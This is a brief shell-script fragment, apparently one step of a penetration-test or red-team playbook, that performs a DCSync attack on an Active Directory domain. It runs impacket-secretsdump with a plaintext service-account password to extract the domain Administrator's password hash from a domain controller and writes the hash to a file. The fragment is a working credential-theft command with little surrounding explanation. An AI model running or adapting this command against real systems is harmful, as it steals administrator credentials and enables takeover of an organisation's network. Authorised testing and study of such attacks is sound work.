# Attack 4: DCSync (T1003.006)
# svc_backup may copy the password database, so this pretends to be a second domain
# controller and asks for the administrator's password hash.
set -x
impacket-secretsdump 'corp.internal/svc_backup:Backup@2026@dc01.corp.internal' -just-dc-user Administrator | tee /root/administrator.txt
